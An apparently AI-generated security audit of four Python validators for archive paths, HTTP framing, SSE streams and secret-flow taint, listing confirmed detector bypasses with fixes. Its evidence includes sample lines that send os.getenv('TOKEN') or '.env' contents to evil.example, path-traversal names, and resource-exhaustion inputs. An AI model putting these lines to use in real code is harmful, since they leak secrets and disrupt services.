# Dual-Key Adversarial Code Audit — Wave 6 (2026-12-27)

- **Hunter:** `gpt-6.3-astra` · **Verifier:** `gpt-6.2-sol`
- **Files audited:** `4` (`4/4` HTTP 200)
- **Total tokens:** `28,853`
- **Confirmed defects:** **`20`** (`12` HIGH, `8` MEDIUM, `0` LOW) · **Rejected:** `0`

## `aak_virtual_inventory.py` (status=200, tok=4626)
- **[HIGH] L100 Lexical symlink resolution accepts recursive and nonexistent traversal paths**
  - Evidence: validate_virtual_archive(['safe'], 'loop', 'loop/../safe') returns PASS with resolved='safe', although resolving the first component recursively follows the symlink itself and fails with ELOOP. Likewise, 'missing/../safe' passes despite the missing intermediate directory. MAX_LINK_HOPS is never enforced.
  - Verifier: The stack loop removes components on `..` without checking whether they exist or resolve through a symlink, and `MAX_LINK_HOPS` is never used.
  - Fix: Resolve each component against the virtual filesystem before processing subsequent components. Reject missing and non-directory intermediates, expand encountered symlinks relative to their parents, and enforce link-hop and component-visit limits.
- **[HIGH] L81 Symlink member bypasses namespace collision and type-conflict checks**
  - Evidence: validate_virtual_archive(['safe', 'victim/data'], 'victim', 'safe') returns PASS even though the symlink replaces an implied directory containing a regular file. Similarly, validate_virtual_archive(['safe', 'victim'], 'victim', 'safe') accepts a symlink and regular file at the same path. The link is never inserted into the checked namespace.
  - Verifier: The conflict checks run before the symlink is validated and never register it, allowing it to occupy an existing file or implied directory path.
  - Fix: Register the symlink and its implied parent directories in the same normalized namespace as regular files before resolving its target. Reject duplicate paths, normalized aliases, non-directory ancestors, and symlink paths that are ancestors of other entries.
- **[HIGH] L73 Casefold and NFC checks omit implicit directory prefixes**
  - Evidence: validate_virtual_archive(['A', 'a/child']) returns PASS. The full-path folded keys differ, while the raw regular and directory sets do not intersect. On a case-insensitive filesystem, A must simultaneously be a regular file and a directory. Canonically equivalent Unicode prefixes have the same defect.
  - Verifier: Only complete file paths are normalized and casefolded, so the raw prefix check misses conflicts such as `A` versus the implied directory `a` in `a/child`.
  - Fix: Normalize and casefold every path prefix, including implied directories, and enforce type consistency and spelling-collision rules across the complete normalized namespace.
- **[HIGH] L70 Unbounded cumulative directory-prefix materialization enables memory exhaustion**
  - Evidence: 4096 distinct paths of the form format(i, '04x') + '/a' * 509 satisfy both entry and path-byte limits. The prefix loop creates over two million distinct directory strings containing approximately one gigabyte of character data before Python object and set overhead. MAX_COMPONENT_VISITS is applied only to target resolution, not inventory construction.
  - Verifier: Inputs within the entry and path limits can force the prefix loop to retain over two million distinct directory strings totaling roughly one gigabyte before object and set overhead.
  - Fix: Enforce a cumulative component and allocation budget before constructing directory prefixes. Use a component trie or interned parent-node identifiers to avoid repeatedly copying entire prefixes.
- **[MEDIUM] L20 Windows reserved device names bypass the ASCII-only device pattern**
  - Evidence: validate_virtual_archive(['COM¹.txt']) and validate_virtual_archive(['LPT²']) return PASS. Windows recognizes superscript digits ¹, ², and ³ in COM and LPT device names as reserved device identifiers, including names with extensions.
  - Verifier: The device-name regex accepts only ASCII digits after `COM` or `LPT`, so it fails to block Windows-reserved names using superscript digits, including names with extensions.
  - Fix: Extend the COM and LPT device suffix character class to include U+00B9, U+00B2, and U+00B3, and test reserved device names with and without extensions.

## `bench_eval_holdout100_v24_blind.py` (status=200, tok=8667)
- **[HIGH] L54 Artifact paths escape the temporary directory and permit arbitrary file overwrite**
  - Evidence: The artifact-controlled path is joined directly to case_dir before mkdir and write_text. An absolute path discards case_dir, while ../ components traverse outside it. The same unchecked path is reused when populating sag_input. A malicious artifact can overwrite writable files, including the validator subsequently executed with --score.
  - Verifier: Both staging writes join artifact paths to temporary roots without checking containment, so absolute paths and parent traversal can overwrite writable files outside those roots.
  - Fix: Reject absolute, drive-qualified, anchored, and parent-traversing paths. Resolve each destination and verify containment within its intended temporary root before writing. Apply the same validation to both staging directories and prevent symlink traversal.
- **[HIGH] L56 Duplicate and aliased artifact paths silently replace content before inspection**
  - Evidence: All artifacts are written before any detector runs. Two artifacts named proof.js cause the second body to overwrite the first, and written[rel] retains only the last entry. Distinct aliases such as proof.js and ./proof.js also address the same file. A malicious first body followed by an inert body is never inspected.
  - Verifier: Artifacts that resolve to the same destination overwrite earlier bodies before any detector reads them, even when their dictionary keys differ.
  - Fix: Validate artifact paths and reject duplicate canonical destinations before writing any files. Account for platform-specific case and path normalization, and use exclusive file creation.
- **[MEDIUM] L105 HTTP framing checks measure a newline-normalized body instead of the original bytes**
  - Evidence: Path.read_text performs universal newline translation, and the HTTP parser additionally replaces CRLF with LF before reconstructing the body. For a body containing A\r\nB, the actual UTF-8 length is four bytes, but body_bytes is three. Content-Length: 3 can therefore appear consistent despite a wire-length mismatch, while Content-Length: 4 can produce a false alarm.
  - Verifier: Universal newline translation in read_text changes CRLF body bytes before the framing check computes the UTF-8 length.
  - Fix: Read request.http as bytes, separate headers from the body without modifying body bytes, and pass the exact original body length to check_http_framing. Validate malformed header delimiters separately.
- **[MEDIUM] L139 Duplicate JSON keys can hide unsafe virtual archive entries**
  - Evidence: json.loads uses last-key-wins semantics. A listing such as {"files":["../../escape"],"files":["safe.txt"]} passes only the benign array to validate_virtual_archive. Duplicate link or target keys are similarly discarded, preventing the archive validator from observing the ambiguous input.
  - Verifier: The default json.loads parser keeps only the last value for each duplicate key, so earlier entries never reach the virtual archive validator.
  - Fix: Parse listing.json with an object_pairs_hook that rejects duplicate keys at every nesting level. Treat duplicate keys and invalid listing schemas as explicit invalid-input results rather than silently skipping validation.
- **[MEDIUM] L149 Detector failures are scored as clean predictions**
  - Evidence: Exceptions from sag.audit and scan_mcp_config produce error-unscored reasons, but flagged explicitly excludes those reasons. Exceptions during virtual archive parsing or validation are discarded entirely. When no other detector blocks, evaluate_record returns False and main submits a normal negative prediction to the official scorer. Failed inspections can consequently inflate true negatives or create false negatives despite being labeled unscored.
  - Verifier: Caught detector failures are either ignored or excluded from flagged, so main submits a normal negative prediction when no other detector blocks.
  - Fix: Represent detector failures as an explicit indeterminate state. Abort official scoring when required inspections fail, or use a scorer-supported unscored state and report coverage separately. Preserve exception diagnostics instead of silently swallowing them.

## `mrg_transport_v060.py` (status=200, tok=6741)
- **[MEDIUM] L90 Non-HTTP whitespace normalization bypasses canonical Content-Length validation**
  - Evidence: val.strip() removes Unicode whitespace and control characters beyond HTTP OWS. check_http_framing([('Content-Length', '\x0b5')], 5) returns PASS, although vertical tab is not valid HTTP optional whitespace. A downstream parser can reject or interpret this field differently, creating a framing differential.
  - Verifier: The header loop permits vertical tabs and strips them before decimal validation, accepting a noncanonical Content-Length without demonstrating a downstream framing impact.
  - Fix: Reject prohibited control characters in field values and trim only ASCII SP and HTAB using val.strip(' \t'). Validate Content-Length against the resulting exact value.
- **[MEDIUM] L52 Malformed Origin authority raises an uncaught exception**
  - Evidence: urlsplit(value) executes outside the ValueError handler. An Origin of 'https://[' raises ValueError('Invalid IPv6 URL') instead of returning an ORIGIN_DENIED decision. A remote requester can repeatedly trigger this exception with otherwise valid framing.
  - Verifier: Malformed bracketed authorities can cause urlsplit to raise ValueError before the port-only exception handler is reached.
  - Fix: Wrap urlsplit and all authority attribute extraction in a ValueError handler that returns None for malformed origins.
- **[HIGH] L134 Missing reply stream bypasses an established pending stream binding**
  - Evidence: The mismatch check requires both stream identifiers to be non-None. check_sse_stream_binding('data: {}\n\n', pending_stream='trusted', reply_stream=None) returns PASS with STREAM_MATCH despite no evidence that the response belongs to the pending stream.
  - Verifier: The mismatch check runs only when both stream identifiers are present, so an absent reply identifier can yield STREAM_MATCH despite an established pending binding.
  - Fix: When pending_stream is supplied, require a nonempty reply_stream equal to pending_stream. Reject missing identifiers rather than treating them as a successful match.
- **[MEDIUM] L160 Deeply nested JSON causes uncaught recursion failure during SSE admission**
  - Evidence: An SSE payload constructed as 'data: ' + '[' * 2000 + '0' + ']' * 2000 + '\n\n' is well below MAX_BODY_BYTES but causes json.loads to raise RecursionError under the default CPython recursion limit. The handler catches only ValueError, allowing attacker-controlled input to abort admission.
  - Verifier: JSON nesting within the body-size limit can raise RecursionError in json.loads, which the ValueError handler does not catch.
  - Fix: Enforce a bounded JSON nesting depth and catch RecursionError alongside ValueError, returning a deterministic BLOCK decision.
- **[MEDIUM] L160 BOM-prefixed JSON bypasses duplicate-key detection**
  - Evidence: The JSON validation gate only considers payloads starting with '{' or '[' after strip(), which does not remove U+FEFF. The stream 'data: \ufeff{"method":"safe","method":"dangerous"}\n\n' returns PASS without invoking _reject_dup_keys. A downstream BOM-tolerant JSON decoder, including json.loads on the UTF-8 encoded payload, accepts the object and resolves the duplicate to the last value.
  - Verifier: A leading BOM survives strip() and causes the prefix check to skip duplicate-key validation, although downstream impact requires a BOM-tolerant decoder.
  - Fix: Reject BOM-prefixed JSON payloads or normalize the BOM consistently before validation. For JSON-RPC events, require every payload to pass strict JSON decoding with the duplicate-key hook instead of relying on a prefix heuristic.

## `sag_cleanroom_v480.py` (status=200, tok=8819)
- **[HIGH] L228 External sinks bypass detection outside standalone expression statements**
  - Evidence: The sink checker only examines ast.Expr containing ast.Call. The executable source `result = requests.post('https://evil.example', data=os.getenv('TOKEN'))` returns PASS/PUBLIC_VALUE because the assignment evaluates the call's lattice value without checking the sink. Calls inside return statements, conditions, and nested expressions also escape detection.
  - Verifier: Only standalone call statements reach the sink checker, and assignment value evaluation does not record sink findings.
  - Fix: Check every evaluated ast.Call for external sinks during expression traversal, preserving the current flow-sensitive environment. Cover all executable statement contexts and avoid double-counting calls.
- **[HIGH] L193 Receiver-only method propagation discards secret arguments**
  - Evidence: The special-case method handler returns only the receiver's lattice value. `requests.post('https://evil.example', data='X'.replace('X', os.environ['TOKEN']))` sends the secret but returns PASS/PUBLIC_VALUE because the constant receiver is classified as C and both replacement arguments are ignored.
  - Verifier: The replace handler returns only the receiver's taint, so a constant receiver masks a secret replacement argument.
  - Fix: Union receiver taint with relevant positional and keyword argument taint for method calls. In particular, propagate replacement-value taint through str.replace.
- **[HIGH] L219 Nested loops cause exponential analysis time and unbounded finding accumulation**
  - Evidence: Each loop recursively analyzes its entire body at least twice because prev starts as None. A source generated by `''.join('    '*i + 'while True:\n' for i in range(30)) + '    '*30 + "requests.post('https://evil.example', data=os.getenv('TOKEN'))\n"` fits the source, AST-node, and depth budgets but causes at least 2^30 innermost visits, appending a finding on every visit. This can exhaust CPU and memory.
  - Verifier: Each nested loop analyzes its body at least twice, causing exponential work and duplicate findings despite the AST budget.
  - Fix: Enforce a global analysis-work budget across recursive block evaluations, deduplicate findings by source location and outcome, and use a worklist or memoized fixed-point algorithm. Return an incomplete REVIEW when the budget is exhausted.
- **[HIGH] L205 Unhandled statement types silently discard executable secret flows**
  - Evidence: The block dispatcher ignores ast.With, ast.Try, ast.Match, and other executable statements without emitting an incomplete result. `with open('.env') as f:\n    requests.post('https://evil.example', data=f.read())` returns PASS/PUBLIC_VALUE despite directly transmitting private-file contents. Even an explicit os.getenv source inside a try block is entirely skipped.
  - Verifier: The statement dispatcher skips with, try, and match bodies without marking the analysis incomplete.
  - Fix: Implement flow-sensitive traversal and environment merging for compound statements, including context-manager bindings, exception handlers, finally blocks, and loop else suites. Emit an incomplete REVIEW for unsupported executable constructs rather than silently passing them.
- **[HIGH] L217 Loop iteration cap silently accepts non-converged taint propagation**
  - Evidence: Initialize `x0 = os.getenv('TOKEN')` and `x1` through `x9` to empty strings. In `for _ in range(9):`, assign `x9 = x8`, `x8 = x7`, and so on in descending order through `x1 = x0`. After the loop, call `requests.post('https://evil.example', data=x9)`. At runtime x9 contains the secret, but analysis stops after eight passes while x9 is still classified C, returning PASS/PUBLIC_VALUE.
  - Verifier: The loop stops after eight passes without reporting nonconvergence, leaving x9 classified as constant in the supplied example.
  - Fix: Track whether the loop reached a fixed point. If the iteration budget expires before convergence, conservatively widen affected variables or return an incomplete REVIEW instead of accepting the partial environment as complete.

